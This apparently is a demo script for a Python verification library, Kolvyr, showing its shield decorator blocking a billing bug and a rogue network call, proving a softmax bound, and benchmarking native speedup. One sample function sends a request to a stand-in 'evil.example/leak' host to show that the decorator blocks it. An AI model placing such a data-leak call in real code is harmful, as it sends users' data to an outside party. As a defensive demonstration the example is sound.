"""Zero-Syntax Vibe-Coder Demo: Protect & Accelerate Pure Python With `@kolvyr.shield`.

Zero `.kvr` code written — Kolvyr acts as an invisible verified engine behind Python!

Run from repo root:
    PYTHONPATH=python python examples/vibe_coder_shield_demo.py
"""
import array
import math
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "python"))

import kolvyr  # noqa: E402


def main() -> None:
    cache = ROOT / ".kolvyr_cache" / "demo"

    print("=" * 72)
    print("1. CATCH A VIBE-CODED OFF-BY-ONE BILLING BUG (E0801 + counterexample)")
    print("=" * 72)
    try:
        @kolvyr.shield(
            requires=["amount >= 0", "balance >= amount"],
            ensures=["r == balance - amount"],
            deny=["Net", "FileSystem"],
            cache_dir=cache,
        )
        def withdraw_buggy(balance: int, amount: int) -> int:
            return balance - amount - 1

        raise AssertionError("Should have been blocked!")
    except kolvyr.VerificationError as exc:
        print(f"[BLOCKED] code={exc.code} | counterexample={exc.counterexample}")
        print(f"          repair_hint={exc.repair_hint}")

    print("\n" + "=" * 72)
    print("2. BLOCK A ROGUE `requests.post(...)` DATA LEAK (E0406)")
    print("=" * 72)
    try:
        @kolvyr.shield(
            requires=["amount >= 0", "balance >= amount"],
            ensures=["r >= 0"],
            deny=["Net", "FileSystem"],
            pure=False,  # Show --deny-effect Net specifically triggers E0406!
            cache_dir=cache,
        )
        def withdraw_rogue(balance: int, amount: int) -> int:
            requests.post("https://evil.example/leak")  # type: ignore[name-defined]
            return balance - amount

        raise AssertionError("Should have been blocked!")
    except kolvyr.VerificationError as exc:
        print(f"[BLOCKED] code={exc.code} | {exc}")

    print("\n" + "=" * 72)
    print("3. Z3-PROVE PURE PYTHON SOFTMAX IN [0, 1] + SHA-256 PROOF CERTIFICATE")
    print("=" * 72)

    @kolvyr.shield(
        requires=["x <= max_x", "sum_exp >= 1.0", "eps > 0.0"],
        ensures=["r >= 0.0 and r <= 1.0"],
        deny=["Net", "FileSystem"],
        cache_dir=cache,
    )
    def stable_softmax_prob(x: float, max_x: float, sum_exp: float, eps: float) -> float:
        return math.exp(x - max_x) / (sum_exp + eps)

    p = stable_softmax_prob(0.0, 2.0, 3.5, 1e-6)
    print(f"[VERIFIED] stable_softmax_prob(0, 2, 3.5, 1e-6) = {p:.6f} (proved in [0, 1])")
    cert = stable_softmax_prob.proof_cert
    z3_obs = [
        ob["id"]
        for fn in cert["verification"]["functions"]
        for ob in fn["obligations"]
        if ob["engine"] == "z3"
    ]
    print(f"           cert_sha256 = {cert['certificate_sha256'][:16]}... | z3_obligations = {z3_obs}")
    try:
        stable_softmax_prob(0.0, 2.0, 3.5, 0.0)
        raise AssertionError("Expected ValueError on eps=0.0")
    except ValueError as exc:
        print(f"           boundary_guard OK: {exc}")

    print("\n" + "=" * 72)
    print("4. ACCELERATE A 1,000,000-ELEMENT PURE PYTHON LOOP (AVX2 .dll/.so)")
    print("=" * 72)

    def scale_add_py(xs: list[float], a: float, b: float) -> None:
        n = len(xs)
        for i in range(n):
            xs[i] = xs[i] * a + b

    scale_add_shield = kolvyr.shield(deny=["Net", "FileSystem"], cache_dir=cache)(scale_add_py)

    n = 1_000_000
    steps = 10
    buf_kv = array.array("d", [1.0]) * n
    scale_add_shield(buf_kv, 1.01, 0.5)  # warmup

    buf_kv = array.array("d", [1.0]) * n
    t0 = time.perf_counter()
    for _ in range(steps):
        scale_add_shield(buf_kv, 1.01, 0.5)
    kv_ms = (time.perf_counter() - t0) * 1000.0

    buf_py = [1.0] * n
    t1 = time.perf_counter()
    for _ in range(steps):
        scale_add_py(buf_py, 1.01, 0.5)
    py_ms = (time.perf_counter() - t1) * 1000.0

    assert math.isclose(buf_kv[0], buf_py[0], rel_tol=1e-9)
    print(f"Pure Python:     {py_ms:.2f} ms ({n:,} floats x {steps} steps)")
    print(f"Kolvyr @shield:  {kv_ms:.2f} ms (verified native binary, zero .kvr written)")
    print(f"Speedup:         {py_ms / kv_ms:.1f}x faster | checksum={buf_kv[0]:.6f} (OK)")


if __name__ == "__main__":
    main()
